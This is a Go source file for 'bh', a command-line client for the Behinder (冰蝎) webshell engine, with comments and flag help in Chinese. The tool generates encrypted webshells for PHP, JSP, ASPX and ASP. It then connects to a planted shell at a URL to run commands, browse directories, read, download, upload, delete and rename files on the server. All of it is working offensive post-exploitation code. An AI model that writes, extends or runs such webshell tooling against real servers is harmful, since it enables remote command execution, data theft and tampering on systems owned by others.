// Command bh 是冰蝎引擎的命令行调试工具（对应哥斯拉那边的 cmd/gzl）。
//
// 用法：
//
//	bh -sh -t php -p 'pass' -o shell.php        # 生成冰蝎马
//	bh -u http://127.0.0.1:8888/shell.php -p 'pass' -info
//	bh -u http://127.0.0.1:8888/shell.php -p 'pass' -exec "id"
//	bh -u http://10.0.0.5/shell.aspx -p 'pass' -ls "C:\\"
//	bh -u ... -get "远端::本地" / -put "本地::远端"
package main

import (
	"context"
	"encoding/base64"
	"flag"
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
	"xuantong/webshelllistener/engines/behinder"
	"xuantong/webshelllistener/engines/behinder/client"
	"xuantong/webshelllistener/engines/behinder/codec"
	"xuantong/webshelllistener/engines/behinder/gen"
	"xuantong/webshelllistener/engines/behinder/payload"
)

func main() {
	var (
		url     = flag.String("u", "", "马地址，例 http://127.0.0.1:8888/shell.php")
		pass    = flag.String("p", "", "冰蝎口令（密钥自动 = md5(口令)[:16]）")
		key     = flag.String("k", "", "直接指定 16 位密钥（默认由口令推导）")
		typ     = flag.String("t", "", "脚本类型 php/jsp/aspx/asp（默认按 URL 后缀推断）")
		tmo     = flag.Duration("timeout", 20*time.Second, "单次请求超时")
		info    = flag.Bool("info", false, "打印基础信息")
		execCmd = flag.String("exec", "", "执行一条命令")
		lsPath  = flag.String("ls", "", "列目录（-ls . 表示当前目录）")
		catPath = flag.String("cat", "", "读文件（打印 base64）")
		getSpec = flag.String("get", "", "下载 远端::本地")
		putSpec = flag.String("put", "", "上传 本地::远端")
		rmPath  = flag.String("rm", "", "删除文件")
		mkPath  = flag.String("mkdir", "", "建目录")
		mvSpec  = flag.String("mv", "", "重命名 旧::新")
		sizeP   = flag.String("size", "", "取文件大小")
		readP   = flag.String("chunk", "", "分片读 远端:偏移:长度")
		genMode = flag.Bool("sh", false, "只生成马文件（不连接）")
		out     = flag.String("o", "", "生成时的输出路径（默认按类型取名）")
		variant = flag.String("variant", "", "生成变体：jspx / ashx / java9")
		codecs  = flag.Bool("codecs", false, "列出支持的脚本类型")
		dump    = flag.String("dump", "", "只打印某个动作的载荷明文到文件（排障用）")
		dumpAct = flag.String("dump-act", "info", "配合 -dump 使用的动作名")
		rawPost = flag.String("rawpost", "", "把本地文件按冰蝎加密后直接 POST 上去并打印原始响应（排障用）")
	)
	flag.Parse()

	if *codecs {
		fmt.Println("冰蝎引擎支持：php / jsp(jspx,java9) / aspx(ashx) / asp")
		return
	}

	if *rawPost != "" {
		lang, err := langOf(*typ)
		if err != nil {
			fatal(err)
		}
		keyK := *key
		if keyK == "" {
			keyK = codec.KeyFromPass(*pass)
		}
		cdc, err := codec.New(lang, keyK)
		if err != nil {
			fatal(err)
		}
		raw, err := os.ReadFile(*rawPost)
		if err != nil {
			fatal(err)
		}
		body, err := cdc.Encode(raw)
		if err != nil {
			fatal(err)
		}
		cli, err := client.New(client.Config{URL: *url, Key: keyK, Lang: lang, Timeout: *tmo, Insecure: true})
		if err != nil {
			fatal(err)
		}
		out, err := cli.CallRaw(context.Background(), &payload.Request{Body: body})
		if err != nil {
			fatal(err)
		}
		fmt.Printf("原始响应 %d 字节:\n%s\n", len(out), out)
		return
	}

	if *dump != "" {
		lang, err := langOf(*typ)
		if err != nil {
			fatal(err)
		}
		keyK := *key
		if keyK == "" {
			keyK = codec.KeyFromPass(*pass)
		}
		cdc, err := codec.New(lang, keyK)
		if err != nil {
			fatal(err)
		}
		p := payload.Params{"act": []byte(*dumpAct), "path": []byte("/tmp"), "cmd": []byte("id")}
		plain, err := payload.Plain(cdc, p)
		if err != nil {
			fatal(err)
		}
		if err := os.WriteFile(*dump, plain, 0o644); err != nil {
			fatal(err)
		}
		fmt.Printf("已写出明文载荷 %s（%d 字节）\n", *dump, len(plain))
		return
	}

	if *genMode {
		lang, err := langOf(*typ)
		if err != nil {
			fatal(err)
		}
		if *pass == "" {
			fatal(fmt.Errorf("-sh 需要 -p <口令>"))
		}
		sh, err := gen.Generate(lang, *pass, *variant)
		if err != nil {
			fatal(err)
		}
		path := *out
		if path == "" {
			path = sh.Filename
		}
		if err := os.WriteFile(path, sh.Data, 0o644); err != nil {
			fatal(err)
		}
		fmt.Printf("已生成 %s（%s，%d 字节，口令 %s，密钥 %s）\n", path, sh.Lang, len(sh.Data), *pass, codec.KeyFromPass(*pass))
		return
	}

	if *url == "" || (*pass == "" && *key == "") {
		fatal(fmt.Errorf("用法: bh -u <马地址> -p <口令> [-info|-exec <命令>|-ls <路径> ...]"))
	}

	h := &engines.Host{ID: "bh-cli", Engine: "behinder", Addr: *url}
	h.Cred.Pass = *pass
	h.Cred.Key = *key
	h.Cred.Codec = *typ
	if h.Cred.Codec == "" {
		if l, err := codec.DetectLangFromURL(*url); err == nil {
			h.Cred.Codec = string(l)
		}
	}

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()

	eng, ok := engines.Get("behinder")
	if !ok {
		fatal(fmt.Errorf("冰蝎引擎未注册"))
	}
	if be, ok := eng.(*behinder.Engine); ok && *tmo > 0 {
		be.Timeout = *tmo
	}
	ses, err := eng.Open(ctx, h)
	if err != nil {
		fatal(err)
	}
	ops, _ := ses.(engines.FileOps)
	fs, _ := ses.(engines.FileStreamer)

	switch {
	case *info:
		kv, err := ses.Info(ctx)
		if err != nil {
			fatal(err)
		}
		for _, k := range sortedKeys(kv) {
			fmt.Printf("%-16s %s\n", k, kv[k])
		}
	case *execCmd != "":
		outStr, err := ses.Exec(ctx, *execCmd)
		if err != nil {
			fatal(err)
		}
		fmt.Print(outStr)
	case *lsPath != "":
		entries, err := ses.ListDir(ctx, *lsPath)
		if err != nil {
			fatal(err)
		}
		for _, e := range entries {
			kind := "-"
			if e.IsDir {
				kind = "d"
			}
			fmt.Printf("%s %-12s %10d  %s  %s\n", kind, e.Perm, e.Size, e.Time, e.Name)
		}
	case *catPath != "":
		data, err := ses.ReadFile(ctx, *catPath)
		if err != nil {
			fatal(err)
		}
		fmt.Println(base64.StdEncoding.EncodeToString(data))
	case *getSpec != "":
		remote, local, err := splitPair(*getSpec)
		if err != nil {
			fatal(err)
		}
		data, err := ses.ReadFile(ctx, remote)
		if err != nil {
			fatal(err)
		}
		if err := os.WriteFile(local, data, 0o644); err != nil {
			fatal(err)
		}
		fmt.Printf("已保存 %s（%d 字节）\n", local, len(data))
	case *putSpec != "":
		local, remote, err := splitPair(*putSpec)
		if err != nil {
			fatal(err)
		}
		data, err := os.ReadFile(local)
		if err != nil {
			fatal(err)
		}
		if err := ses.WriteFile(ctx, remote, data); err != nil {
			fatal(err)
		}
		fmt.Printf("已写入 %s（%d 字节）\n", remote, len(data))
	case *rmPath != "":
		if err := ses.Delete(ctx, *rmPath); err != nil {
			fatal(err)
		}
		fmt.Println("已删除")
	case *mkPath != "":
		if ops == nil {
			fatal(fmt.Errorf("该引擎不支持建目录"))
		}
		if err := ops.Mkdir(ctx, *mkPath); err != nil {
			fatal(err)
		}
		fmt.Println("已创建")
	case *mvSpec != "":
		from, to, err := splitPair(*mvSpec)
		if err != nil {
			fatal(err)
		}
		if ops == nil {
			fatal(fmt.Errorf("该引擎不支持重命名"))
		}
		if err := ops.Rename(ctx, from, to); err != nil {
			fatal(err)
		}
		fmt.Println("已重命名")
	case *sizeP != "":
		if fs == nil {
			fatal(fmt.Errorf("该引擎不支持取文件大小"))
		}
		n, err := fs.FileSize(ctx, *sizeP)
		if err != nil {
			fatal(err)
		}
		fmt.Println(n)
	case *readP != "":
		f := strings.Split(*readP, ":")
		if len(f) != 3 {
			fatal(fmt.Errorf("分片读格式: 远端:偏移:长度"))
		}
		off, _ := strconv.ParseInt(f[1], 10, 64)
		n, _ := strconv.Atoi(f[2])
		if fs == nil {
			fatal(fmt.Errorf("该引擎不支持分片读"))
		}
		data, err := fs.ReadChunk(ctx, f[0], off, n)
		if err != nil {
			fatal(err)
		}
		fmt.Printf("%d 字节（chunkLimit=%d）\n", len(data), fs.ChunkLimit())
	default:
		kv, err := ses.Info(ctx)
		if err != nil {
			fatal(err)
		}
		for _, k := range sortedKeys(kv) {
			fmt.Printf("%-16s %s\n", k, kv[k])
		}
	}
}

func langOf(s string) (codec.Lang, error) {
	if strings.TrimSpace(s) == "" {
		return "", fmt.Errorf("请用 -t 指定脚本类型 php/jsp/aspx/asp")
	}
	return codec.NormalizeLang(s)
}

// splitPair 用「::」分隔左右两段：路径里本来就可能带冒号（C:\…），
// 用双冒号才不会把盘符误当成分隔符。
func splitPair(s string) (string, string, error) {
	a, b, ok := strings.Cut(s, "::")
	if !ok || a == "" || b == "" {
		return "", "", fmt.Errorf("参数格式应为 左::右（%q）", s)
	}
	return a, b, nil
}

func sortedKeys(m map[string]string) []string {
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	for i := 1; i < len(keys); i++ {
		for j := i; j > 0 && keys[j] < keys[j-1]; j-- {
			keys[j], keys[j-1] = keys[j-1], keys[j]
		}
	}
	return keys
}

func fatal(err error) {
	fmt.Fprintln(os.Stderr, "错误:", err)
	os.Exit(1)
}

var _ = behinder.DetectLang
